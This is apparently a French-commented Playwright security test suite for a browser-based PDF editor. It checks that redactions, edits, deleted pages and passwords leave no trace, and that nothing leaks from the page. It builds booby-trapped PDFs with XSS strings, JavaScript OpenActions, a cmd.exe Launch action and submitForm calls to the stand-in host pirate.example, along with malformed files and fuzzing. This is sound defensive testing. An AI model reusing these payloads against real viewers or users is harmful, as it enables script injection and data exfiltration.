// Contrôle de sécurité, en boucle : réseau, stockage, PDF piégés, données résiduelles dans les fichiers exportés.
// Usage : npm run build, puis node tests/securite.cjs [tours]
const { chromium } = require('playwright'), http = require('http'), fs = require('fs'), path = require('path'), os = require('os'), { execFileSync: x } = require('child_process'), crypto = require('crypto')
const tours = +process.argv[2] || 3, DIST = path.join(__dirname, '../dist'), OUT = fs.mkdtempSync(path.join(os.tmpdir(), 'pdf-secu-')); let m, b, ok = 0; const ko = []
const yes = (v, l) => { if (v) ok++; else { ko.push(l); console.log('✗ ' + l) } }
const types = { html: 'text/html', js: 'text/javascript', css: 'text/css', svg: 'image/svg+xml', woff2: 'font/woff2' }
const serve = log => new Promise(r => { const s = http.createServer((q, a) => { let n = []; q.on('data', c => n.push(c)); q.on('end', () => { log.push({ m: q.method, u: q.url, h: JSON.stringify(q.headers), b: Buffer.concat(n).toString('latin1') }); const f = path.join(DIST, decodeURIComponent(new URL(q.url, 'http://x').pathname).replace(/\/$/, '/index.html')); if (!f.startsWith(DIST) || !fs.existsSync(f)) return a.writeHead(404).end(); a.writeHead(200, { 'content-type': types[f.split('.').pop()] || 'application/octet-stream' }).end(fs.readFileSync(f)) }) }).listen(0, '127.0.0.1', () => r(s)) })
/** Tout ce que contient un PDF, décompressé : objets, textes, images, historique. */
const inside = f => { const d = new m.PDFDocument(fs.readFileSync(f)); let s = fs.readFileSync(f).toString('latin1') + d.saveToBuffer('decompress,ascii').asString(); for (let i = 1; i < d.countObjects(); i++) { const o = d.newIndirect(i).resolve(); s += String(o); if (o.isDictionary()) o.forEach(v => { if (v.isString()) s += v.asString() }) } for (let i = 0; i < d.countPages(); i++) s += d.loadPage(i).toStructuredText('').asText(); return s }
const has = (s, w) => s.includes(w) || s.toLowerCase().includes(Buffer.from(w, 'latin1').toString('hex')) || s.includes([...w].join('\0'))
async function secretPdf(w) {
  const { PDFDocument, PDFName, PDFHexString } = require('@cantoo/pdf-lib'), d = await PDFDocument.create(), f = await d.embedFont('Helvetica')
  for (let i = 0; i < 2; i++) { const p = d.addPage([595, 842]); p.drawText('Dossier ordinaire', { x: 60, y: 760, size: 14, font: f }); p.drawText(i ? w.page : w.masque, { x: 60, y: 700, size: 14, font: f }); if (!i) p.drawText(w.modif, { x: 60, y: 640, size: 14, font: f }) }
  d.setTitle('Dossier ' + w.masque); d.setSubject(w.masque); const c = d.context, o = c.nextRef(), k = c.nextRef(); c.assign(k, c.obj({ Title: PDFHexString.fromText(w.masque), Parent: o, Dest: [d.getPage(0).ref, 'Fit'] })); c.assign(o, c.obj({ Type: 'Outlines', First: k, Last: k, Count: 1 })); d.catalog.set(PDFName.of('Outlines'), o)
  const f0 = path.join(OUT, w.nom + '.pdf'); fs.writeFileSync(f0, await d.save()); return f0
}
/** PDF hostiles : scripts, lancements, HTML dans les noms, structures impossibles. */
async function traps() {
  const { PDFDocument, PDFName, PDFString } = require('@cantoo/pdf-lib'), X = '<img src=x onerror="window.pirate=1"><script>window.pirate=1</script>', out = {}
  { const d = await PDFDocument.create(), p = d.addPage([400, 400]), c = d.context, js = s => c.obj({ S: 'JavaScript', JS: PDFString.of(s) }); d.setTitle(X); d.setAuthor(X); d.catalog.set(PDFName.of('OpenAction'), js('app.alert(1);window.pirate=1;this.submitForm("https://pirate.example/")'))
    p.drawText('<img src=x onerror=window.pirate=1>', { x: 20, y: 300, size: 10 }); const t = d.getForm().createTextField('n"><img src=x onerror=window.pirate=1>'); t.setText(X); t.addToPage(p, { x: 20, y: 200, width: 200, height: 20 }); const s = d.getForm().createDropdown('liste'); s.addOptions([X, 'b']); s.addToPage(p, { x: 20, y: 160, width: 200, height: 20 })
    const L = a => c.register(c.obj({ Type: 'Annot', Subtype: 'Link', Rect: [20, 100, 200, 140], A: a })); p.node.addAnnot(L(c.obj({ S: 'URI', URI: PDFString.of('javascript:window.pirate=1') }))); p.node.addAnnot(L(c.obj({ S: 'Launch', F: PDFString.of('cmd.exe') }))); p.node.addAnnot(L(c.obj({ S: 'SubmitForm', F: PDFString.of('https://pirate.example/') })))
    p.node.addAnnot(c.register(c.obj({ Type: 'Annot', Subtype: 'FreeText', Rect: [20, 40, 300, 80], Contents: PDFString.of(X), DA: PDFString.of('/Helv 10 Tf 0 g') }))); out['script' ] = Buffer.from(await d.save()) }
  const pdf = (body, n = 4) => Buffer.from(`%PDF-1.4\n${body}\ntrailer<</Root 1 0 R/Size ${n}>>\n%%EOF`)
  out.geante = pdf('1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj\n2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj\n3 0 obj<</Type/Page/Parent 2 0 R/MediaBox[0 0 9999999 9999999]>>endobj')
  out.boucle = pdf('1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj\n2 0 obj<</Type/Pages/Kids[2 0 R]/Count 99999>>endobj')
  out.externe = pdf('1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj\n2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj\n3 0 obj<</Type/Page/Parent 2 0 R/MediaBox[0 0 300 300]/Resources<</XObject<</I 4 0 R>>>>/Contents 5 0 R>>endobj\n4 0 obj<</Type/XObject/Subtype/Image/Width 1/Height 1/FS/URL/F(https://pirate.example/i.png)/Length 0>>stream\n\nendstream endobj\n5 0 obj<</Length 4>>stream\n/I Do\nendstream endobj', 6)
  out.vide = Buffer.alloc(0); out.html = Buffer.from('<script>window.pirate=1</script>'); return out
}
const page = async (log, port) => { const c = await b.newContext({ acceptDownloads: true, locale: 'fr-FR', viewport: { width: 1300, height: 900 } }), p = await c.newPage(); p.ext = []; c.on('request', r => { const u = r.url(); if (!/^(blob|data):/.test(u) && !u.startsWith(`http://127.0.0.1:${port}/`)) p.ext.push(u) }); p.on('dialog', d => { if (d.type() !== 'beforeunload') p.alerte = d.message(); d.accept() }); p.on('websocket', w => p.ext.push(w.url())); p.setDefaultTimeout(20000); await p.goto(`http://127.0.0.1:${port}/`); return p }
const load = async (p, files) => { const [fc] = await Promise.all([p.waitForEvent('filechooser'), p.getByRole('button', { name: 'Choisir un PDF' }).click()]); await fc.setFiles(files) }
const ready = p => p.waitForFunction(() => document.querySelector('.sheet canvas:not(.wait)') && !document.querySelector('.busy'))
const at = async (p, i, X, Y) => { const q = await p.locator('.sheet').nth(i).boundingBox(), k = q.width / 595; return [q.x + X * k, q.y + Y * k] }
const dl = async (p, n, act) => { const [d] = await Promise.all([p.waitForEvent('download'), act ? act() : p.getByRole('button', { name: 'Télécharger le PDF' }).click()]), f = path.join(OUT, n); await d.saveAs(f); return f }

/** Parcours complet avec des secrets uniques : aucun ne doit quitter le navigateur ni rester dans le fichier exporté. */
async function secrets(t) {
  const log = [], s = await serve(log), port = s.address().port, h = () => crypto.randomBytes(5).toString('hex'), w = { nom: 'nom' + h(), masque: 'Masque' + h(), modif: 'Modif' + h(), page: 'Page' + h(), ajout: 'Ajout' + h(), mdp: 'Mdp' + h() }, p = await page(log, port)
  await load(p, await secretPdf(w)); await ready(p); await p.waitForTimeout(500)
  await p.locator('.tools').getByRole('button', { name: 'Modifier le texte', exact: true }).click(); await p.waitForTimeout(400); await p.mouse.click(...await at(p, 0, 90, 198)); await p.waitForSelector('.textedit'); await p.keyboard.press('Control+A'); await p.keyboard.type('Texte corrigé'); await p.keyboard.press('Escape')
  await p.locator('.tools').getByRole('button', { name: 'Masquer', exact: true }).click(); await p.mouse.move(...await at(p, 0, 50, 122)); await p.mouse.down(); await p.mouse.move(...await at(p, 0, 300, 150), { steps: 6 }); await p.mouse.up(); await p.waitForTimeout(300)
  await p.locator('.tools').getByRole('button', { name: 'Ajouter du texte', exact: true }).click(); await p.mouse.click(...await at(p, 0, 100, 400)); await p.waitForSelector('.textedit'); await p.keyboard.type(w.ajout); await p.keyboard.press('Escape'); await p.waitForTimeout(300)
  await p.locator('.pages li button').nth(1).click(); await p.locator('.pact').getByRole('button', { name: 'Supprimer' }).click(); await p.waitForFunction(() => document.querySelectorAll('.pages li').length === 1)
  const f = await dl(p, `t${t}.pdf`), all = inside(f)
  yes(has(all, w.ajout), 'texte ajouté absent du fichier'); yes(!has(all, w.masque), 'zone masquée encore présente dans le fichier (texte, sommaire ou métadonnées)'); yes(!has(all, w.modif), 'ancien texte encore présent après correction'); yes(!has(all, w.page), 'page supprimée encore présente dans le fichier'); yes(!has(all, w.nom) && !/\/(home|Users|tmp)\//.test(all), 'nom ou chemin du fichier d’origine dans l’export')
  await p.locator('.tools').getByRole('button', { name: 'Sélection', exact: true }).click(); await p.keyboard.press('Escape'); await p.getByRole('button', { name: 'Mot de passe', exact: true }).click(); await p.getByLabel('Mot de passe', { exact: true }).last().fill(w.mdp); await p.getByLabel('Confirmation').fill(w.mdp)
  { const g = await dl(p, `v${t}.pdf`, () => p.getByRole('button', { name: 'Protéger et télécharger' }).click()), raw = fs.readFileSync(g).toString('latin1'); let r = ''; try { x('pdfinfo', [g], { stdio: 'pipe' }); r = 'ouvert' } catch (e) { r = String(e.stderr) } yes(!raw.includes(w.ajout) && !raw.includes(w.mdp), 'contenu lisible malgré le mot de passe'); yes(/password/i.test(r), 'fichier protégé ouvert sans mot de passe'); yes(/AES-256/.test(x('pdfinfo', ['-upw', w.mdp, g]).toString()), 'chiffrement plus faible que AES-256') }
  const st = await p.evaluate(async () => ({ l: JSON.stringify(localStorage) + JSON.stringify(sessionStorage), c: document.cookie, i: (await indexedDB.databases()).map(d => d.name), k: await caches.keys(), s: (await navigator.serviceWorker.getRegistrations()).length }))
  yes(st.l === '{}{}' && !st.c && !st.i.length && !st.k.length && !st.s, 'données laissées dans le navigateur : ' + JSON.stringify(st))
  const sent = JSON.stringify(log); for (const [k, v] of Object.entries(w)) yes(!sent.includes(v), `« ${k} » envoyé au serveur`); yes(log.every(r => r.m === 'GET' && !r.b && !r.u.includes('?')), 'requête autre qu’une simple lecture'); yes(!p.ext.length, 'contact avec un autre site : ' + p.ext); yes(log.every(r => !/"cookie"/.test(r.h)), 'cookie envoyé')
  await p.context().close(); s.close(); return log.length
}
/** PDF piégés : rien ne s'exécute, rien ne sort, le site reste utilisable. */
async function hostile() {
  const log = [], s = await serve(log), port = s.address().port, T = await traps()
  await Promise.all(Object.entries(T).map(async ([n, buffer]) => { const p = await page(log, port), t0 = Date.now(); await load(p, { name: `<img src=x onerror=window.pirate=1>${n}.pdf`, mimeType: 'application/pdf', buffer }); await p.waitForFunction(() => !document.querySelector('.busy') && (document.querySelector('.sheet') || document.querySelector('.toast')), null, { timeout: 30000 }).catch(() => yes(false, `${n} : le site reste bloqué`)); await p.waitForTimeout(700)
    if (n === 'script') { await p.locator('.widgets input').first().click().catch(() => {}); await p.mouse.click(...await at(p, 0, 160, 400)); await p.getByRole('button', { name: 'Propriétés du fichier' }).click(); await p.waitForTimeout(300); await dl(p, 'script.pdf') }
    yes(!await p.evaluate(() => window.pirate), `${n} : script exécuté`); yes(!p.alerte, `${n} : alerte ouverte`); yes(!p.ext.length, `${n} : contact extérieur ${p.ext}`); yes(p.context().pages().length === 1, `${n} : fenêtre ouverte`); yes(Date.now() - t0 < 30000, `${n} : trop long`); await p.context().close() })); s.close()
}
/** Barrières du navigateur : même du code malveillant dans la page ou le moteur ne pourrait rien envoyer. */
async function walls() {
  const log = [], s = await serve(log), port = s.address().port, p = await page(log, port), vol = await serve(log2 = []), V = `http://127.0.0.1:${vol.address().port}/vol`
  const r = await p.evaluate(async V => { const o = {}; o.fetch = await fetch(V, { method: 'POST', body: 'x' }).then(() => 'passé', () => 'bloqué'); o.image = await new Promise(k => { const i = new Image(); i.onload = i.onerror = () => k('fini'); i.src = V + '?img' }); navigator.sendBeacon(V, 'x'); const f = document.createElement('form'); f.action = V; f.method = 'POST'; f.target = '_blank'; document.body.append(f); f.submit(); const e = document.createElement('script'); e.textContent = 'window.inline=1'; document.body.append(e); const d = document.createElement('iframe'); d.src = V + '?cadre'; document.body.append(d); await new Promise(k => setTimeout(k, 600)); o.inline = !!window.inline; return o }, V)
  yes(r.fetch === 'bloqué', 'fetch externe possible'); yes(!r.inline, 'script injecté exécuté'); yes(!log2.length, 'fuite possible par : ' + log2.map(q => q.m + q.u)); 
  await p.getByText('Essayer avec un exemple').click(); await ready(p); const w = p.workers()[0], z = await w.evaluate(async V => { let f; try { await fetch(V); f = 'passé' } catch { f = 'bloqué' } return { f, x: typeof XMLHttpRequest, w: typeof WebSocket, i: typeof indexedDB } }, V); yes(z.f === 'bloqué' && z.x === 'undefined' && z.w === 'undefined' && z.i === 'undefined', 'le moteur PDF peut communiquer : ' + JSON.stringify(z)); yes(!log2.length, 'fuite depuis le moteur')
  await p.context().close(); s.close(); vol.close()
}
let log2
/** Fichiers abîmés au hasard : le moteur ne doit ni se bloquer ni laisser le site inutilisable. */
async function fuzz(t) {
  const log = [], s = await serve(log), port = s.address().port, p = await page(log, port), src = fs.readFileSync(path.join(DIST, 'exemple.pdf')); let seed = t * 7919 + 1; const R = n => (seed = (seed * 48271) % 2147483647) % n
  for (let i = 0; i < 8; i++) { const c = Buffer.from(src); for (let k = 0; k < 5 + R(300); k++) c[R(c.length)] = R(256); const cut = i % 3 ? c : c.subarray(0, R(c.length)); await p.goto(`http://127.0.0.1:${port}/`); await load(p, { name: 'abime.pdf', mimeType: 'application/pdf', buffer: cut }); await p.waitForFunction(() => !document.querySelector('.busy') && (document.querySelector('.sheet') || document.querySelector('.toast') || document.querySelector('dialog')), null, { timeout: 20000 }).then(() => yes(true), () => yes(false, `fichier abîmé ${t}/${i} : site bloqué`)) }
  await p.goto(`http://127.0.0.1:${port}/`); await p.getByText('Essayer avec un exemple').click(); await ready(p).then(() => yes(true), () => yes(false, 'site inutilisable après un fichier abîmé')); yes(!p.ext.length, 'contact extérieur (fichier abîmé)'); await p.context().close(); s.close()
}
;(async () => {
  m = await import('mupdf'); b = await chromium.launch(); const run = (n, f) => f().catch(e => yes(false, `${n} : ${e.message.split('\n').slice(0, 4).join(' ')}`))
  for (let t = 1; t <= tours; t++) { const a = ok, k = ko.length; await Promise.all([run('secrets', () => secrets(t)), run('pièges', hostile), run('barrières', walls), run('fichiers abîmés', () => fuzz(t))]); console.log(`tour ${t} : ${ok - a} contrôles réussis, ${ko.length - k} en échec`) }
  await b.close(); console.log(`\n${ok} réussis, ${ko.length} en échec`); process.exit(ko.length ? 1 : 0)
})()
